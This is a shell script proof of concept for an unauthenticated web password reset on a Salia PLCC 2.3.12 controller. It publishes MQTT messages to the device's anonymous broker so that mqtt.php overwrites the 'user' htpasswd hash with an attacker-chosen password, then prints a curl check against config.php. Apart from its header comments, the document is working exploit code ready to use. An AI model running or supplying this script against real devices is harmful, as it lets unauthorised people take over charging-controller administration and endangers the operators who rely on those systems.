#!/bin/sh
# SALIAPLCC-F6 - unauthenticated web administrator password reset on Salia PLCC 2.3.12.
# The MQTT broker allows anonymous access and mqtt.php rewrites /etc/htpasswd/.htpasswd
# for the "user" account with a hash of the supplied payload.
#
# Usage: ./poc.sh <host> [port] [new-password]

HOST="${1:?usage: $0 <host> [port] [new-password]}"
PORT="${2:-1883}"
PASS="${3:-attacker2026x}"

# First publish also serves as a subscription warm-up for QoS 0.
mosquitto_pub -h "$HOST" -p "$PORT" -t 'port0/salia/changeuserpass' -m 'warmup'
sleep 1
mosquitto_pub -h "$HOST" -p "$PORT" -t 'port0/salia/changeuserpass' -m "$PASS"

sleep 2
echo "Verify with: curl -s -o /dev/null -w '%{http_code}\\n' -u user:$PASS http://$HOST/config.php"
echo "Expected: 200 (before the publish: 401)"
